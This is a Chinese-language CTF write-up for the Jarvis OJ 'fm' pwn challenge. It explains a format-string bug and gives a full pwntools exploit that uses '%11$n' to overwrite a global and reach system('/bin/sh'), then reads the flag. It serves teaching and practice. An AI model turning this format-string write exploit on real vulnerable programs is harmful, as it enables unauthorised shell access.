---
title: jarvisoj_fm 题解
tags:
  - CTF
  - 平台：CTF2
  - 题解
  - pwn
  - 格式化字符串
  - 任意写
categories:
  - - CTF题解
    - Pwn
date: 2026-12-07 11:40:00
---


# jarvisoj_fm 题解

## 0x00 题目元数据

| 项目 | 信息 |
| --- | --- |
| 来源 | Jarvis OJ（fm） |
| Arch | `i386-32-little` |
| RELRO | `Partial RELRO` |
| Stack（Canary） | `Canary found` |
| NX | `NX enabled` |
| PIE | `No PIE (0x8048000)` |
| Stripped | `No` |
| libc | 2.23（Ubuntu 16.04） |
| 远端 | `a20afffd0d039f4cef81a16c.tcp-ctf2.dasctf.com:9999`（TLS，SNI=host） |

## 0x01 漏洞点

`main` 的逻辑很短：

```c
read(0, buf, 0x50);
printf(buf);                       // 直接把输入当格式串
printf("%d!\n", x);
if (x == 4)
{
    puts("running sh...");
    system("/bin/sh");
}
```

`buf` 在 `esp+0x2c`，长度只有 `0x50`。全局变量 `x` 位于 `.bss` 的 **0x804a02c**，初值是 3。只要把它改成 4 就能进 `system("/bin/sh")`。

有 Canary 挡着，栈溢出走不通，但 `printf(buf)` 是一个现成的格式化字符串漏洞：`%n` 会把"已经输出的字符数"写进对应参数指向的地址。

## 0x02 利用思路

先确定 `buf` 在 `printf` 参数里的位置：输入 `aaaa%p%p%p...`，`0x61616161` 出现在第 **11** 个参数。

把 `0x804a02c` 放在 payload 开头，它本身就是第 11 个参数；前面 4 个地址字节会被 `printf` 原样输出，所以此时已输出计数正好是 4。`%11$n` 就把 4 写进 `x`：

```python
payload = p32(0x804a02c) + b'%11$n'
```

长度 9 字节，远小于 `read` 的 `0x50` 上限。

## 0x03 EXP

```python
#!/usr/bin/env python3
from pwn import *

context(arch='i386', os='linux', log_level='info')
e = ELF('./pwn')

io = remote('a20afffd0d039f4cef81a16c.tcp-ctf2.dasctf.com', 9999,
            ssl=True, sni='a20afffd0d039f4cef81a16c.tcp-ctf2.dasctf.com')

X = 0x804a02c          # 全局变量 x，初值 3；等于 4 时走 system("/bin/sh")

io.sendline(p32(X) + b'%11$n')
io.sendline(b'id; cat /flag')
print(io.recvall(timeout=5).decode('latin-1', 'ignore'))
```

## 0x04 结果

```
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)
CTF2{4092fae5-be95-4c34-82d1-cb1f33d6f0d3}
```

## 0x05 小结

- `%n` 写入的值等于"当前已经输出的字符数"，所以把目标地址放在最前面时，写入值天然就是地址长度（32 位为 4），不需要 `%c` 填充。
- `read` 只给了 `0x50` 字节，payload 必须短。这里手搓 9 字节最稳，`fmtstr_payload` 生成的%hhn 多字节写法反而没有优势，还可能超长。
